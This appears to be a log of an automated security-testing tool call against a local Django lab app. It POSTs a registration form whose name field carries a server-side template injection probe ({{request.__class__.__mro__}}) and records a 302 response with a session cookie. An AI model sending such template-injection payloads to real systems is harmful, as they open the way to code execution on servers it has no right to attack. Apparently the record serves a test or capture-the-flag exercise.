# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: step1_submit_mro_no_redirect
- **Call ID**: 3ELNQkM1cXKOGWv2Hl00FeHJfOz

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: csrftoken=GuktZTDv2eRllZ8tHhYCz5LU5li1VVvO'
https: auto
keyword: Location
method: POST
packet: |-
    POST /accounts/register/step1/ HTTP/1.1
    Host: 127.0.0.1:32790
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Cookie: csrftoken=GuktZTDv2eRllZ8tHhYCz5LU5li1VVvO
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 198

    csrfmiddlewaretoken=6i0Yp5DlbAsgS2RmhJvpxO3gp1bdUOmbCCaheO6G3E9r3RPFOQjRWJE0kcj4FzHP&name={{request.__class__.__mro__}}&password=SecurePass123!
redirect-times: 0
regexp-match: Location|sessionid
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32790/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32790/accounts/register/step1/ (https=false)
[info] request packet (460 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32790
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: csrftoken=GuktZTDv2eRllZ8tHhYCz5LU5li1VVvO
Content-Type: application/x-www-form-urlencoded
Content-Length: 143

csrfmiddlewaretoken=6i0Yp5DlbAsgS2RmhJvpxO3gp1bdUOmbCCaheO6G3E9r3RPFOQjRWJE0kcj4FzHP&name={{request.__class__.__mro__}}&password=SecurePass123!
[info] remote 127.0.0.1:32790 is open
[info] dns: 197ns, connect: 189.631µs, server: 11.958043ms, total: 12.502449ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:460] saved to /home/djx/yakit-projects/temp/http-request-3891763056.txt
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-2927755702.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 28 May 2026 07:37:55 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=ddpf2c3rzkw7p45dyk7jiq34h1ycqenz; expires=Thu, 11 Jun 2026 07:37:55 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


[info] searching keyword pattern: Location
[info] keyword match:
   2 | Date: Thu, 28 May 2026 07:37:55 GMT
   3 | Server: WSGIServer/0.2 CPython/3.9.2
   4 | Content-Type: text/html; charset=utf-8
   5 > Location: /accounts/register/step2/
        ^~~~~~~~~                          
   6 | X-Frame-Options: DENY
   7 | Vary: Cookie
   8 | X-Content-Type-Options: nosniff

[info] searching regexp pattern: Location|sessionid
[info] regexp match:
   2 | Date: Thu, 28 May 2026 07:37:55 GMT
   3 | Server: WSGIServer/0.2 CPython/3.9.2
   4 | Content-Type: text/html; charset=utf-8
   5 > Location: /accounts/register/step2/
        ^~~~~~~~~                          
   6 | X-Frame-Options: DENY
   7 | Vary: Cookie
   8 | X-Content-Type-Options: nosniff

[info] regexp match:
   8 | X-Content-Type-Options: nosniff
   9 | Referrer-Policy: same-origin
  10 | Cross-Origin-Opener-Policy: same-origin
  11 > Set-Cookie:  sessionid=ddpf2c3rzkw7p45dyk7jiq34h1ycqenz; expires=Thu, 11 Jun 2026 07:37:55 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
                     ^~~~~~~~~~                                                                                                                        
  12 | Content-Length: 0
  13 | 
  14 | 

``````````

## STDERR

(empty)
